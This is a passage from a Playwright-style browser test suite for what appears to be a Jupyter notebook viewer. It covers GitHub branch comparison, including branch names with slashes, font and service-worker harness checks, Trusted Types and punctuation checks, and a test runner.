  const branches = [{ name: 'main' }, { name: 'experiment' }, { name: 'ablation' }];
  return run({
    hash: '#/github/o/r/blob/main/t.ipynb', settle: 400,
    raw: u => {
      if (u.includes('/main/')) return { body: JSON.stringify(oldNb) };
      if (u.includes('/experiment/')) return { body: JSON.stringify(newNb) };
      return null;
    },
    api: u => {
      if (/\/branches/.test(u)) return { body: branches };
      if (/\/commits/.test(u)) return { body: [] };
      if (/\/repos\/o\/r$/.test(u.split('?')[0])) return { body: { default_branch: 'main' } };
      return null;
    },
  }, async ({ page }) => {
    await page.click('#compare-btn');
    await page.waitForSelector('#compare-branches:not([hidden]) .branch-pill');
    const pills = await page.evaluate(() => [...document.querySelectorAll('#compare-branches .branch-pill')].map(b => b.textContent));
    assert(pills.join(' ') === 'experiment ablation', pills);

    await page.locator('#compare-branches .branch-pill', { hasText: 'experiment' }).click();
    assert(await page.inputValue('#compare-base') === 'experiment', 'branch pill did not fill #compare-base');
    await page.click('#compare-form button[type="submit"]');
    await page.waitForSelector('.diffview');
    assert(await page.evaluate(() => /2 modified/.test(document.querySelector('#d-summary').textContent)), 'branch diff failed');
  });
});

test('slash branch names: pasted GitHub URLs open and compare against branches with slashes (including private repos)', () => {
  const branches = [{ name: 'main' }, { name: 'feat/cross-gpu-infra' }];
  return run({
    hash: '#/github/o/r/blob/main/nb.ipynb', settle: 400,
    init: `localStorage.setItem('nbv.token', JSON.stringify('ghp_testtoken'))`,
    raw: () => ({ status: 404 }),
    api: u => {
      if (/\/branches/.test(u)) return { body: branches };
      if (/\/commits/.test(u)) return { body: [] };
      if (/\/repos\/o\/r$/.test(u.split('?')[0])) return { body: { default_branch: 'main' } };
      if (/\/contents\/nb\.ipynb\?ref=main$/.test(u)) return { body: JSON.stringify(oldNb) };
      if (/\/contents\/cross-gpu-infra\/nb\.ipynb\?ref=feat$/.test(u)) return { status: 404, body: { message: 'Not Found' } };
      if (/\/contents\/nb\.ipynb\?ref=feat%2Fcross-gpu-infra$/.test(u)) return { body: JSON.stringify(newNb) };
      return null;
    },
  }, async ({ page }) => {
    await page.click('#compare-btn');
    await page.fill('#compare-other', 'https://github.com/o/r/blob/feat/cross-gpu-infra/nb.ipynb');
    await page.click('#compare-form button[type="submit"]');
    await page.waitForSelector('.diffview');
    assert(await page.evaluate(() => /2 modified/.test(document.querySelector('#d-summary').textContent)), 'slash-branch compare failed');
  });
});

/* ---------- harness ---------- */

// If the injected faces stop reaching a page, text lays out with no glyph metrics: every line box collapses and a dozen
// tests elsewhere fail over zero height and lines that never wrap. This names the fault once, and says which of the two
// ways it happened: the injection stopped running, or the site stopped reading the variables it replaces.
test('harness: the bundled faces reach the page, so text has real metrics', () => run({
  hash: H, settle: 300,
  raw: nb([md('word '.repeat(200)), code('print(1)')]),
}, async ({ page }) => {
  const r = await page.evaluate(() => {
    const face = el => (el ? getComputedStyle(el).fontFamily : 'not found');
    const height = el => (el ? Math.round(el.getBoundingClientRect().height) : 0);
    // Lines of a paragraph, counted by where the wrapped text starts a new row.
    const lines = el => {
      if (!el) return 0;
      const range = document.createRange();
      range.selectNodeContents(el);
      return new Set([...range.getClientRects()].map(x => Math.round(x.top))).size;
    };
    const p = document.querySelector('.cells p');
    const pre = document.querySelector('.cells pre');
    return {
      sans: document.fonts.check('16px "nbv-test-sans"'),
      mono: document.fonts.check('16px "nbv-test-mono"'),
      prose: face(p), code: face(pre), h: height(p), lines: lines(p), codeH: height(pre),
    };
  });
  const say = (...parts) => [
    'The browser suite gives every page the repo’s own fonts, so notebook text has real metrics on a machine with none.',
    'If tests/harness.js changed: TEST_FONTS must keep the @font-face rules and point --serif, --mono, --nb-sans and --nb-mono at them, and open() must keep injecting it before the page runs.',
    'If the site changed: notebook prose and code must keep using those four variables, or the injected faces apply to nothing and layout depends on the host again.',
    ...parts,
  ].join('\n      ');
  assert(r.sans && r.mono, say(`Bundled faces loaded: sans ${r.sans}, mono ${r.mono}.`));
  assert(/nbv-test-sans/.test(r.prose) && /nbv-test-mono/.test(r.code), say(`Prose font: ${r.prose}. Code font: ${r.code}.`));
  assert(r.h > 0 && r.lines > 1 && r.codeH > 0, say(`Prose box: ${r.h}px over ${r.lines} line(s). Code box: ${r.codeH}px.`));
}));

// Once the worker takes over it answers every same-origin request itself, and its own fetch is bound by the policy
// delivered with sw.js. Production is https, where `connect-src https:` covers the site; the tests serve http, so
// harness.js names the test origin too. Without that line the worker's fetch dies, the page is handed Response.error(),
// and the request shows up as net::ERR_FAILED with no server hit and no route event. This asks for a file the page has
// not already loaded, after the worker is in control, so it exercises that path instead of the preload cache.
test('harness: the worker can still fetch the site once it takes over', () => run({ hash: '', settle: 400 }, async ({ page }) => {
  await page.waitForFunction(() => !!(navigator.serviceWorker && navigator.serviceWorker.controller), null, { timeout: 10000 });
  const r = await page.evaluate(async () => {
    const src = document.querySelector('link[rel="preload"][as="font"]').getAttribute('href');
    const face = new FontFace('nbv-test-late', `url(${src}?late=1)`);
    document.fonts.add(face);
    return face.load().then(() => 'loaded', e => 'error: ' + (e && e.name));
  });
  assert(r === 'loaded', 'A font requested after the worker took over did not load: ' + r + '.\n      tests/harness.js must keep the test origin in the CSP it serves (connect-src), or the worker cannot fetch the site\u2019s own files once it controls the page.');
}));

/* ---------- typography ---------- */

test('harness: the Trusted Types policy turned nothing away in this run', () => {
  assert(!refused.length, `${refused.length} refused: ${[...new Set(refused)].slice(0, 3).join(' | ')}`);
});
test('viewer copy: the interface reads like the docs', () => {
  assert(!copyStrays.length, [
    'Straight punctuation in the text the viewer renders:',
    ...copyStrays.slice(0, 6),
    copyStrays.length > 6 ? `... and ${copyStrays.length - 6} more` : '',
    '',
    'Write an apostrophe as U+2019 and a quoted label as U+201C and U+201D. Notebook source and output are not site copy and are left out.',
  ].filter(Boolean).join('\n      '));
  // Guards the scan: a filtered run reads too few pages to prove anything.
  assert(copyPages >= 20, `only ${copyPages} pages were read, so this test needs the rest of the suite: run npm test without a name filter`);
});

/* ---------- runner ---------- */

(async () => {
  const only = process.argv[2];
  await start();
  let failed = 0;
  for (const t of tests.filter(t => !only || t.name.includes(only))) {
    const t0 = Date.now();
    running = t.name;
    try { await t.fn(); console.log(`PASS  ${t.name}  (${Date.now() - t0} ms)`); } catch (e) { failed++; console.log(`FAIL  ${t.name}\n      ${String(e.message).slice(0, 600)}`); }
  }
  await stop();
  console.log(failed ? `\n${failed} failed` : '\nall passed');
  process.exit(failed ? 1 : 0);
})();
